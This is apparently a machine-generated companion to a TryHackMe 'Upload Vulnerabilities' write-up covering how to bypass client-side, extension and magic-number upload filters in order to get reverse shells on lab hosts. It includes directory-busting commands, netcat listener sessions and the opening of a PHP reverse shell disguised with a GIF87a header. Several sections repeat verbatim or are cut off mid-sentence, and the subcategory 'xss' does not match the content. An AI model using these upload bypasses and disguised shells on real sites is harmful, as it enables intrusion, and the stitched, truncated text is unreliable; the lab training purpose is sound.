# Upload Vulnerabilities

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C1C473006DC2E5E5`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Upload Vulnerabilities.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Upload%20Vulnerabilities.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

It's challenge time! Head over to jewel.uploadvulns.thm. Take what you've learned in this room and use it to get a shell on this machine. As per usual, your flag is in /var/www/. Bear in mind that this challenge will be an accumulation of everything you've learnt so far, so there may be multiple filters to bypass. The attached wordlist might help. Also remember that not all webservers have a PHP backend... If you need a help, there are a series of hints here. Additionally, there is a full video walkthrough available for this challenge here. first use gobuster and found admin,content then check source code and every image is save on HER.png* gobuster dir --url http://jewel.uploadvulns.thm/content -w UploadVulnsWordlist.txt -t 60 -x jpg | tee gobuster-content-default found before uploading your shell.js /ABH.jpg (Status: 200) [Size: 705442] /AXD.jpg (Status: 200) [Size: 380] /LKQ.jpg (Stat

## Concept

It's challenge time! Head over to jewel.uploadvulns.thm. Take what you've learned in this room and use it to get a shell on this machine. As per usual, your flag is in /var/www/. Bear in mind that this challenge will be an accumulation of everything you've learnt so far, so there may be multiple filters to bypass. The attached wordlist might help. Also remember that not all webservers have a PHP backend... If you need a help, there are a series of hints here. Additionally, there is a full video walkthrough available for this challenge here. first use gobuster and found admin,content then check source code and every image is save on HER.png* gobuster dir --url http://jewel.uploadvulns.thm/content -w UploadVulnsWordlist.txt -t 60 -x jpg | tee gobuster-content-default found before uploading your shell.js /ABH.jpg (Status: 200) [Size: 705442] /AXD.jpg (Status: 200) [Size: 380] /LKQ.jpg (Stat

## Objective

Reproduce the documented solution for Upload Vulnerabilities and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Remote Code Execution
- Bypassing Client-Side Filtering
- Bypassing Server-Side Filtering: File Extensions
- Bypassing Server-Side Filtering: Magic Numbers

## Tools

gobuster, feroxbuster, dirb, burpsuite, curl, netcat, python, file

## Phases

### analysis: Remote Code Execution

It's all well and good overwriting files that exist on the server. That's a nuisance to the person maintaining the site, and may lead to some vulnerabilities, but let's go further; let's go for RCE! Remote Code Execution (as the name suggests) would allow us to execute code arbitrarily on the web server. Whilst this is likely to be as a low-privileged web user account (such as www-data on Linux servers), it's still an extremely serious vulnerability. Remote code execution via an upload vulnerabi

```bash
feroxbuster --url http://shell.uploadvulns.thm -w /usr/share/wordlists/dirb/common.txt -t 60 -C 404,403

[####################] - 2s      4614/4614    0/s     http://shell.uploadvulns.thm/resources => Directory listing (add -e to scan)
```

**Expected:** ┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 41286
Linux f300b6aced54 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 15:34:12 up  1:14,  0 users,  load average: 0.00, 0.02, 0.04
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
cd /var/www
ls
flag.txt
html
cat flag.txt
<REDACTED_FLAG>

### exploitation: Bypassing Client-Side Filtering

We'll begin with the first (and weakest) line of defence: Client-Side Filtering. As mentioned previously, client-side filtering tends to be extremely easy to bypass, as it occurs entirely on a machine that you control. When you have access to the code, it's very easy to alter it. There are four easy ways to bypass your average client-side file upload filter: Turn off Javascript in your browser -- this will work provided the site doesn't require Javascript in order to provide basic functionality.

```bash
feroxbuster --url http://java.uploadvulns.thm -w /usr/share/wordlists/dirb/common.txt -t 60 -C 404,403

[####################] - 0s      4614/4614    0/s     http://java.uploadvulns.thm/images => Directory listing (add -e to scan)
```

**Expected:** ┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 41070
Linux a73553061b26 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 16:11:08 up  1:51,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
ls
bin
boot
dev
etc
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
cd /var/www/
whoami
www-data
ls
flag.txt
html
cat flag.txt
<REDACTED_FLAG>
$

### exploitation: Bypassing Server-Side Filtering: File Extensions

Time to turn things up another notch! Client-side filters are easy to bypass -- you can see the code for them, even if it's been obfuscated and needs processed before you can read it; but what happens when you can't see or manipulate the code? Well, that's a server-side filter. In short, we have to perform a lot of testing to build up an idea of what is or is not allowed through the filter, then gradually put together a payload which conforms to the restrictions. For the first part of this task

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 45994
Linux a2b9a5609bd8 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 16:42:55 up  2:23,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
cat /var/www/flag.txt
<REDACTED_FLAG>

### exploitation: Bypassing Server-Side Filtering: Magic Numbers

We've already had a look at server-side extension filtering, but let's also take the opportunity to see how magic number checking could be implemented as a server-side filter. As mentioned previously, magic numbers are used as a more accurate identifier of files. The magic number of a file is a string of hex digits, and is always the very first thing in a file. Knowing this, it's possible to use magic numbers to validate file uploads, simply by reading those first few bytes and comparing them ag

Documented artifact:
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ ls
cmd.php  magic.php  revshell.php  revshell.png                                                                                           
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ file magic.php   
magic.php: PHP script, ASCII text                                                                                           
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ nano magic.php                                                                                               
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ file magic.php
magic.php: ASCII text                                                                                           
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ nano magic.php                                                                                           
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ hexeditor magic.php      

┌──(

**Expected:** hexeditor magic.php
...
──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ file magic.php
magic.php: GIF image data, version 87a, 15370 x 28735
...
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 59304
Linux 94d79a333b8d 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 17:09:23 up  2:49,  0 users,  load average: 0.00, 0.14, 0.13
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
cat /var/www/flag.txt
<REDACTED_FLAG>
$

### exploitation: Bypassing Server-Side Filtering: Magic Numbers (command 2)

We've already had a look at server-side extension filtering, but let's also take the opportunity to see how magic number checking could be implemented as a server-side filter. As mentioned previously, magic numbers are used as a more accurate identifier of files. The magic number of a file is a string of hex digits, and is always the very first thing in a file. Knowing this, it's possible to use magic numbers to validate file uploads, simply by reading those first few bytes and comparing them ag

Documented artifact:
GIF87a
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP

**Expected:** hexeditor magic.php
...
──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ file magic.php
magic.php: GIF image data, version 87a, 15370 x 28735
...
┌──(kali㉿kali)-[~/Downloads/learning_uploadvuln]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 59304
Linux 94d79a333b8d 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 17:09:23 up  2:49,  0 users,  load average: 0.00, 0.14, 0.13
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
cat /var/www/flag.txt
<REDACTED_FLAG>
$

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Upload Vulnerabilities.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Upload%20Vulnerabilities.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
